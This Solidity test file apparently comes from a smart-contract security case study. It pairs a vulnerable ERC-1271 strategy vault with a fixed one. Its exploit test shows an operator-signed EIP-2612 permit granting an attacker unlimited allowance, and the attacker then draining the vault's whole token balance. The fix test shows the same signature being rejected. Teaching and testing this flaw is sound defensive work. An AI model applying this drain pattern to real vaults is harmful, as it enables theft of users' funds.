// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {MiniTest} from "./utils/MiniTest.sol";
import {
    PermitERC20,
    StrategyVaultERC1271Fixed,
    StrategyVaultERC1271Vulnerable
} from "../src/Case03_Erc1271PermitDrain.sol";

contract Case03_Erc1271PermitDrainTest is MiniTest {
    PermitERC20 usdc;
    StrategyVaultERC1271Vulnerable vulnVault;
    StrategyVaultERC1271Fixed fixedVault;

    uint256 operatorPk = 0xA11CE;
    address operator;
    address attacker = address(0xBAD);

    function setUp() public {
        operator = vm.addr(operatorPk);
        usdc = new PermitERC20();
        vulnVault = new StrategyVaultERC1271Vulnerable(operator);
        fixedVault = new StrategyVaultERC1271Fixed();

        usdc.mint(address(vulnVault), 250_000e6);
        usdc.mint(address(fixedVault), 250_000e6);
    }

    function _signPermitDigest(address owner, address spender, uint256 value, uint256 nonce, uint256 deadline)
        internal
        view
        returns (bytes memory)
    {
        bytes32 structHash = keccak256(abi.encode(usdc.PERMIT_TYPEHASH(), owner, spender, value, nonce, deadline));
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", usdc.DOMAIN_SEPARATOR(), structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(operatorPk, digest);
        return abi.encodePacked(r, s, v);
    }

    function test_Exploit_UnscopedErc1271AllowsOffChainPermitDrain() public {
        uint256 deadline = block.timestamp + 1 hours;
        bytes memory sig =
            _signPermitDigest(address(vulnVault), attacker, type(uint256).max, usdc.nonces(address(vulnVault)), deadline);

        vm.startPrank(attacker);
        usdc.permit(address(vulnVault), attacker, type(uint256).max, deadline, sig);
        usdc.transferFrom(address(vulnVault), attacker, 250_000e6);
        vm.stopPrank();

        assertEq(usdc.balanceOf(attacker), 250_000e6, "attacker drained vault via EIP-2612 permit");
        assertEq(usdc.balanceOf(address(vulnVault)), 0, "vulnerable vault drained");
    }

    function test_Fix_UnapprovedPermitSignatureRejected() public {
        uint256 deadline = block.timestamp + 1 hours;
        bytes memory sig =
            _signPermitDigest(address(fixedVault), attacker, type(uint256).max, usdc.nonces(address(fixedVault)), deadline);

        vm.prank(attacker);
        vm.expectRevert(PermitERC20.InvalidSignature.selector);
        usdc.permit(address(fixedVault), attacker, type(uint256).max, deadline, sig);

        assertEq(usdc.balanceOf(address(fixedVault)), 250_000e6, "fixed vault balance untouched");
    }
}
